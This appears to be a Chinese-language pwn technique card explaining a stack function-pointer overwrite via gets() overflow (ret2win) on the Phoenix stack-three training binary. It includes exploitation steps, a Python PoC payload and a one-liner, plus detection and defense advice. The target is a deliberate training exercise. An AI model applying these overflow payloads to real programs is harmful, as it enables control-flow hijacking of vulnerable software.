---
id: binary-pwn-stack-adjacent-function-pointer-overwrite-ret2win
title: 栈上相邻局部函数指针覆盖：gets 溢出改写结构体内函数指针，经程序自身间接调用实现 ret2win
type: scenario
domain: binary
path: binary/pwn/stack
technique: adjacent-function-pointer-overwrite
aliases:
- 函数指针覆盖
- hackvist.point
- phoenix stack-three
- local function pointer hijack
- 不覆盖返回地址的 ret2win
tags:
- binary
- pwn
- stack-overflow
- function-pointer
- gets
- ret2win
- x86-64
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V748
  verified_at: '2026-11-14T09:42:41+08:00'
  notes: 已对照原文及27张截图核对：struct{buffer[64];(*fp)()}布局与gdb反汇编(rbp-0x50/rbp-0x10、call rdx)一致；phoenix-amd64 complete_level=0x40069d及成功回显一致；已修正卡内将同一phoenix-amd64 4字节部分覆盖误标为32位的表述。未验证点：原文hackvist示例的exploit.py实际仅48+6字节、与64字节偏移不一致（原文自身笔误），成功截图(rsi=0x555555555179)与反汇编布局为准。
---

## 一句话结论

当函数栈帧中 `char buffer[N]` 后面紧邻一个函数指针变量（结构体成员如 `int (*fp)()`），且程序在 `gets(buffer)` 之后检查 `if (fp) fp();` 时，用 N 字节填充加目标函数地址（无 PIE 时的后门地址）覆盖该指针，就能让程序自己的间接调用点执行任意指定函数——不必触碰返回地址，也没有 canary 问题。

## 原理

- **栈布局**：局部结构体 `{ char buffer[64]; volatile int (*point)(); }` 的两个成员在栈上相邻分配（x86-64 例：buffer 在 `[rbp-0x50]`、函数指针在 `[rbp-0x10]`，中间有对齐空隙）。`gets` 按行读取、不检查长度，写入超过 64 字节即溢出到函数指针所在位置。
- **控制流劫持点**：程序随后执行 `if (hackvist.point) { ... hackvist.point(); }`，编译器把 point 装入寄存器（如 `mov rax,[rbp-0x10]`、`call rax`/`call rdx`）。只要覆盖值非零，分支就成立并调用它——把后门函数地址（如 `complete_level` 0x40069d、PIE 下运行时 0x555555555179）填入即完成 ret2win。
- **偏移定位**：用递增字母串（AAAABBBBCCCC…RRRR）填充，程序会把指针值打印出来（如 `0x5252525251515151`，R=0x52、Q=0x51 落入指针区域）并可观察到 SIGSEGV；按可见字符反推缓冲区边界与指针字段范围（64 字节后即指针）。
- **与返回地址覆盖的区别**：不修改 saved RBP/RIP，只改局部变量，因此不会触发栈保护对返回地址的检查（若开了 canary，溢出跨越 canary 仍会失败；该入门题无 canary）；执行完目标函数后程序行为仍按原逻辑（如后门内 exit(0)）。
- **为什么成立**：C 语言把函数指针当作普通变量存于栈上，`gets`/`strcpy` 等无边界写入越过缓冲区后，相邻变量的值由攻击者决定；而程序信任该变量作为间接调用目标。

## 触发条件

- 程序使用 `gets`/`strcpy`/`scanf("%s")` 等无边界函数写入定长缓冲区。
- 缓冲区之后（同一栈帧内）存在函数指针或可被解释为函数指针的局部变量，且后续代码会检查并调用它。
- 无 canary 或溢出不跨过 canary；目标函数地址已知（无 PIE，或经泄露/部分覆盖获得）。
- 存在一个不会被正常调用的目标函数（后门/win/complete_level）。

## 利用步骤

1. 观察源码/反汇编确认结构体成员顺序与指针字段偏移（64 字节 buffer + 对齐）。
2. 用递增字母模式填充确定指针被覆盖的字节范围，观察打印出的 Function Pointer 值与崩溃寄存器。
3. `objdump -d ./program | grep complete_level`（或 gdb `p abracadabra`）取得目标函数地址。
4. 构造 payload：`b"A"*64 + p64(func_addr)`，经 stdin/文件传入；程序调用函数指针后输出成功信息（如 `Congratulations, you've finished phoenix/stack-three :) Well done!`）。

## PoC

64 位（exploit.education phoenix amd64 stack-three）：

```python
# payload: A*64 + complete_level@0x40069d（无 PIE）
import sys
sys.stdout.buffer.write(b"A"*64 + (0x40069d).to_bytes(8, "little"))
```

```bash
python exploit.py > exp
./stack-three < exp
# calling function pointer @ 0x40069d
# Congratulations, you've finished phoenix/stack-three :) Well done!
```

同一 phoenix-amd64 题也可用 4 字节部分覆盖（指针初值为 0，仅改写低 4 字节；原文写法）：`python -c 'print "A"*64 + "\x9d\x06\x40\x00"' | ./stack-three`。

## 变体与关联

- 覆盖相邻 int 判断变量绕过校验（不改函数指针）见 `binary-pwn-stack-adjacent-local-variable-overwrite-check-bypass`。
- 覆盖返回地址的经典 32 位 gets ret2win 见 `binary-pwn-stack-32bit-gets-ret2win-backdoor`。
- 覆盖栈上函数指针后由寄存器跳转执行 shellcode 的变体见 `binary-pwn-stack-ret2reg-call-eax-stack-shellcode`。
- 其他「数据当函数指针」目标：GOT/PLT、C++ vtable、fini_array 等，见对应卡。

## 检测与防御

- 禁用 `gets`（C11 已移除），改用 `fgets`/`read` 并按缓冲区长度截断；编译开启 `-D_FORTIFY_SOURCE=2`、栈保护（`-fstack-protector-all`）与 PIE/ASLR。
- 静态检测：查找结构体内「缓冲区 + 函数指针」相邻布局且用无边界函数填充的代码模式。
- 运行检测：崩溃前打印的 Function Pointer 指向非代码段/字母模式值、`call rax/rdx` 目标落在栈地址或非法地址。
